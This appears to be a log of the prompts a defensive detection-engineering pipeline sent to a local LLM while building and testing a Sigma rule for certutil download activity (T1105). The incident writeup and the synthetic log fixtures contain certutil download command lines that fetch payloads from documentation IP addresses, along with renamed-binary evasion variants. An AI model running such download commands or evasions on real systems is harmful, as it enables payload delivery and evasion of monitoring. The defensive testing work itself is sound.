# Prompts Sent to Local Ollama (`qwen3:8b`)

Every prompt below was captured directly from `evidence/prompts.jsonl` during the live uncached run (`OLLAMA_HOST=http://127.0.0.1:11434`, `OLLAMA_MODEL=qwen3:8b`, `OLLAMA_THINK=0`, `FOUNDRY_NO_CACHE=1`).

All 5 calls are listed in exact execution order with their measured wall-clock elapsed times.

---

## Call 1 — `ingest` (48.079 s, 898 chars, `think=false`, `cached=false`)

### System Prompt

```text
You are a Threat Intelligence Analyst. You normalize threats and extract the DETECTABLE behaviors with precise MITRE ATT&CK mapping. You never invent IOCs; when unsure you label the claim an assumption. Output ONLY the requested JSON.
```

### User Prompt

```text
Normalize this threat into a JSON object with keys: title, summary, platforms (list), attack_techniques (list of ATT&CK IDs like T1105), iocs (list), references (list). Source type: writeup. Source ref: Synthetic incident writeup (defensive lab scenario): On work.

THREAT:
Synthetic incident writeup (defensive lab scenario): On workstation ws-01.lab.internal, an adversary abused the signed Windows utility certutil.exe to download a second-stage payload over HTTP using command lines such as 'certutil.exe -urlcache -split -f http://198.51.100.25/payload.exe \Temp\payload.exe' and a '-verifyctl' variant retrieving from 'http://203.0.113.10/stage2.dll'. This is classic living-off-the-land download activity mapped to MITRE ATT&CK T1105 (Ingress Tool Transfer). To evade naive process-path rules, the binary may also be copied and renamed on disk (for example \Users\Public\update-helper.exe or \Users\Public\util-copy.exe) while retaining its PE OriginalFileName ('CertUtil.exe') and download flags. Detection rules must catch both standard and renamed certutil download invocations while avoiding false positives on legitimate certutil '-hashfile', '-store my', and '-decode' operations or unrelated administrative tools on srv-files-02.lab.internal.
```

### Observed Output Summary

Returned valid JSON normalizing the threat as `Living-off-the-Land Certutil Download Activity`, platform `["Windows"]`, technique `["T1105"]`, and 6 synthetic IOCs.

---

## Call 2 — `extract` (57.690 s, 1,265 chars, `think=false`, `cached=false`)

### System Prompt

```text
You are a Threat Intelligence Analyst. You normalize threats and extract the DETECTABLE behaviors with precise MITRE ATT&CK mapping. You never invent IOCs; when unsure you label the claim an assumption. Output ONLY the requested JSON.
```

### User Prompt

```text
From this threat, list the DETECTABLE behaviors as a JSON array. Each item: id, description, attack_technique, log_source ({category, product, service}), telemetry_fields (list), rationale, evidence (one of confirmed|inferred|assumed).

Threat: Living-off-the-Land Certutil Download Activity
Summary: An adversary abused the signed Windows utility certutil.exe to download a second-stage payload over HTTP using command lines. The binary may also be copied and renamed on disk while retaining its PE OriginalFileName and download flags. Detection must account for both standard and renamed certutil download invocations.
Techniques: ['T1105']
```

### Observed Output Summary

Returned a 2-item JSON array under `T1105`: (1) `certutil.exe` HTTP payload download (`category: process`, `evidence: confirmed`), and (2) copying/renaming `certutil.exe` while retaining `OriginalFileName` and download flags (`category: file`, `evidence: inferred`).

---

## Call 3 — `red_team_r1` (65.542 s, 921 chars, `think=false`, `cached=false`)

### System Prompt

```text
You are a Detection QA engineer on a purple team. You stress-test your own organization's Sigma rules before they ship, the way a developer fuzzes their own code. Your deliverable is SYNTHETIC LOG EVENTS — the JSON records a SIEM would index — used as unit-test fixtures. You never output code, commands, or anything runnable: only log records. Emit EXACTLY 2 log events — the 2 STRONGEST, most realistic DOCUMENTED, publicly-catalogued ATT&CK variants of the same behavior (e.g. T1036.003 Rename System Utilities, LOLBAS entries) that this rule SHOULD catch but may miss if it is anchored on a brittle field. Not a long list of trivial mutations — your two best real-world attacks. An event the rule misses is a coverage gap the defender must close before deploying — finding it here is the entire point. Go beyond trivial casing and whitespace changes. Do NOT claim success — a deterministic engine tests every event you emit. Output ONLY a JSON array of exactly two items; each item: {id, mutation_class, severity (low|medium|high), description, event:{...}}.
```

### User Prompt

```text
Generate EXACTLY 2 test-fixture log events that probe this Sigma rule for coverage gaps — your two strongest, most realistic attacks, not a long list. Return a JSON array of two items; each: {id, mutation_class, severity, description, event}. `event` = a FLAT JSON object with keys Image, OriginalFileName, CommandLine, ParentImage (use RFC 5737 test URLs like http://198.51.100.25/stage.bin and end the JSON array with `]`) describing a documented variant of the same behavior — one this rule OUGHT to catch, but might miss if it keys on a brittle field. Base each variant on the catalogued techniques below.

Rule under test: Certutil Remote File Download (T1105)
Rule detection logic: {'selection_img': {'Image|endswith': '\\certutil.exe'}, 'selection_flags': {'CommandLine|contains': ['-urlcache', '-verifyctl']}, 'condition': 'selection_img and selection_flags'}

CATALOGUED TECHNIQUE VARIANTS (public references) (retrieved from the detection knowledge base — adapt, don't ignore):
- [LOLBAS Project · T1105] LOLBAS — Certutil.exe download primitives: certutil.exe is a signed Microsoft binary that can download arbitrary files, living off the land past application allowlisting. Download primitives: 'certutil -…
- [MITRE ATT&CK · T1036.003] Masquerading: Rename System Utilities (T1036.003): Adversaries rename legitimate system utilities such as certutil.exe, rundll32.exe, mshta.exe, or powershell.exe to evade security monitoring that keys on the ut…
- [MITRE ATT&CK · T1105] Ingress Tool Transfer (T1105): Adversaries transfer tools or other files from an external system into a compromised environment. Files may be copied in over C2, or pulled down with native uti…
```

### Observed Output Summary

Returned 2 proposed variants (`T1105-LOLBAS-Rename` and `T1105-LOLBAS-URL-Obfuscation`), but the second JSON object closed with `]` instead of `}`, causing the parser to reject the malformed JSON (`0` committed attacks). The deterministic 15-mutation battery independently caught `3/15` renamed-binary evasions and triggered Round 2 repair.

---

## Call 4 — `author_r2` (20.212 s, 340 chars, `think=false`, `cached=false`)

### System Prompt

```text
You are a senior Blue-Team Detection Engineer. You author precise, standards-aligned Sigma rules that are ROBUST BY CONSTRUCTION — a strong first version a detection team can build on, not a fragile draft. Anchor on the BEHAVIOR, not on one brittle string: key on rename-resistant, high-fidelity telemetry (OriginalFileName, IMPHASH, signed-publisher) AND the command-line INTENT (the flags/arguments that make the action malicious), so a renamed or relocated binary still fires. Prefer a small AND of two independent signals over a single equality match — that alone defeats the most common documented evasions (rename, path relocation, casing). When handed EVIDENCE of proven attacks or false positives from a prior round, re-author to close those exact gaps without reintroducing brittleness. Output ONLY a fenced ```yaml Sigma rule.
```

### User Prompt

```text
Write ONE Sigma rule (fenced ```yaml block) detecting the behavior below. Include a logsource block, a title, a level (informational|low|medium|high|critical), and a detection block with named selections and a condition.
LOG SOURCE — the rule MUST target `category: file`.
AVAILABLE FIELDS — the fixed test telemetry carries exactly these field names: ['CommandLine', 'Hostname', 'Image', 'OriginalFileName', 'ParentImage']. Your rule may reference ONLY these fields. A selection keyed on any other field can never fire against this telemetry, and the rule will be scored broken.
SUPPORTED MODIFIERS — use ONLY these: |contains, |startswith, |endswith, |re, |all, |cased. A plain YAML list of values already means OR (there is no |in modifier in Sigma). Do NOT use aggregations (count/near), |cidr, |base64*, |gt/|gte/|lt/|lte, |fieldref, |expand or |windash — a deterministic engine must evaluate this rule, and it will reject anything else.
Do NOT use |cased on Windows filenames (OriginalFileName, Image) — Windows filenames are case-insensitive.
EXACT YAML SYNTAX (no space before |; selection keys are YAML mappings, never lists of |modifiers):
  detection:
    selection_a:
      FieldA: 'ValueA'
    selection_b:
      CommandLine|contains:
        - '-flag1'
        - '-flag2'
    condition: selection_a and selection_b

Threat: Living-off-the-Land Certutil Download Activity
Techniques: ['T1105']
Behaviors:
- T1105: Adversary uses certutil.exe to download a second-stage payload over HTTP using command lines. [process]
- T1105: Adversary may copy and rename certutil.exe on disk while retaining its PE OriginalFileName and download flags. [file]

PRIOR-ART DETECTIONS (retrieved from the detection knowledge base — adapt, don't ignore):
- [SigmaHQ · T1105/T1027] Suspicious File Downloaded From Direct IP Via Certutil.EXE: Detects certutil.exe used with download flags to retrieve files. Peer-reviewed SigmaHQ rule (author Nasreddine Bencherchali, Nextron Systems). CRITICAL PATTERN:…
- [SigmaHQ-pattern · T1036.003] Renamed System Utility Executed (OriginalFileName mismatch): Detects execution of a renamed system utility by comparing the PE metadata OriginalFileName / InternalName against the on-disk Image basename: when a known syst…
- [SigmaHQ · T1027/T1105] Suspicious Download Via Certutil.EXE: Suspicious Download Via Certutil.EXE T1027 T1105 Detects the execution of certutil with certain flags that allow the utility to download files. logsource proces…

The previous rule was judged **brittle**. Below is the COMPLETE set of gaps found across ALL rounds so far. Author ONE rule that closes EVERY gap at once — fires on all of the attack events AND stays silent on all of the benign events. Do NOT fix one and reopen another: a fix that reintroduces a gap already listed here is not acceptable.

MUST CATCH — 3 attack event(s) that have evaded a prior rule (fire on every one of these):
- [binary-rename] Rename the binary on disk (certutil.exe→svchost_update.exe) — Image-only rules bypass
    event: {"Image": "\\SystemRoot\\System32\\svchost_update.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "svchost_update.exe -urlcache -split -f http://198.51.100.25/payload.exe \\Temp\\payload.exe", "ParentImage": "\\SystemRoot\\System32\\cmd.exe", "Hostname": "ws-01.lab.internal"}
- [binary-rename] Rename the binary on disk (certutil.exe→svchost_update.exe) — Image-only rules bypass
    event: {"Image": "\\SystemRoot\\System32\\svchost_update.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "svchost_update.exe -verifyctl -f -split http://203.0.113.10/stage2.dll \\Temp\\stage2.dll", "ParentImage": "\\SystemRoot\\System32\\cmd.exe", "Hostname": "ws-01.lab.internal"}
- [binary-rename] Rename the binary on disk (certutil.exe→svchost_update.exe) — Image-only rules bypass
    event: {"Image": "\\SystemRoot\\System32\\svchost_update.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "svchost_update -urlcache -f http://192.0.2.40/tool.bin \\ProgramData\\tool.bin", "ParentImage": "\\SystemRoot\\System32\\cmd.exe", "Hostname": "ws-02.lab.internal"}

Strategy: anchor on the BEHAVIOUR — rename-resistant telemetry (OriginalFileName / IMPHASH / signed publisher) AND the command-line intent that makes the action malicious — so the attack variants are caught while the benign look-alikes are excluded by that same intent. Two independent signals ANDed together usually separates them.
```

### Observed Output Summary

Returned a valid Sigma YAML rule (`Certutil Download Activity via Renamed Binary (T1105)`) keying on `OriginalFileName|startswith: 'CertUtil.exe'` AND `CommandLine|contains: ['-urlcache', '-split', '-verifyctl', '-f']`. Scored `TP=3/3`, `FP=0/4`, `0/15` battery evasions, and `2/2` synthetic renamed-binary detections.

---

## Call 5 — `red_team_r2` (83.870 s, 1,250 chars, `think=false`, `cached=false`)

### System Prompt

```text
You are a Detection QA engineer on a purple team. You stress-test your own organization's Sigma rules before they ship, the way a developer fuzzes their own code. Your deliverable is SYNTHETIC LOG EVENTS — the JSON records a SIEM would index — used as unit-test fixtures. You never output code, commands, or anything runnable: only log records. Emit EXACTLY 2 log events — the 2 STRONGEST, most realistic DOCUMENTED, publicly-catalogued ATT&CK variants of the same behavior (e.g. T1036.003 Rename System Utilities, LOLBAS entries) that this rule SHOULD catch but may miss if it is anchored on a brittle field. Not a long list of trivial mutations — your two best real-world attacks. An event the rule misses is a coverage gap the defender must close before deploying — finding it here is the entire point. Go beyond trivial casing and whitespace changes. Do NOT claim success — a deterministic engine tests every event you emit. Output ONLY a JSON array of exactly two items; each item: {id, mutation_class, severity (low|medium|high), description, event:{...}}.
```

### User Prompt

```text
Generate EXACTLY 2 test-fixture log events that probe this Sigma rule for coverage gaps — your two strongest, most realistic attacks, not a long list. Return a JSON array of two items; each: {id, mutation_class, severity, description, event}. `event` = a FLAT JSON object with keys Image, OriginalFileName, CommandLine, ParentImage (use RFC 5737 test URLs like http://198.51.100.25/stage.bin and end the JSON array with `]`) describing a documented variant of the same behavior — one this rule OUGHT to catch, but might miss if it keys on a brittle field. Base each variant on the catalogued techniques below.

Rule under test: Certutil Download Activity via Renamed Binary (T1105)
Rule detection logic: {'selection_a': {'OriginalFileName|startswith': 'CertUtil.exe'}, 'selection_b': {'CommandLine|contains': ['-urlcache', '-split', '-verifyctl', '-f']}, 'condition': 'selection_a and selection_b'}

CATALOGUED TECHNIQUE VARIANTS (public references) (retrieved from the detection knowledge base — adapt, don't ignore):
- [LOLBAS Project · T1105] LOLBAS — Certutil.exe download primitives: certutil.exe is a signed Microsoft binary that can download arbitrary files, living off the land past application allowlisting. Download primitives: 'certutil -…
- [MITRE ATT&CK · T1036.003] Masquerading: Rename System Utilities (T1036.003): Adversaries rename legitimate system utilities such as certutil.exe, rundll32.exe, mshta.exe, or powershell.exe to evade security monitoring that keys on the ut…
- [MITRE ATT&CK · T1105] Ingress Tool Transfer (T1105): Adversaries transfer tools or other files from an external system into a compromised environment. Files may be copied in over C2, or pulled down with native uti…
```

### Observed Output Summary

Returned 2 valid JSON attack proposals (`T1105-LOLBAS-Rename` and `T1105-LOLBAS-Command`). Both were caught by the repaired rule (`0/2` engine-verified evasions), converging the loop with verdict `real-coverage`.
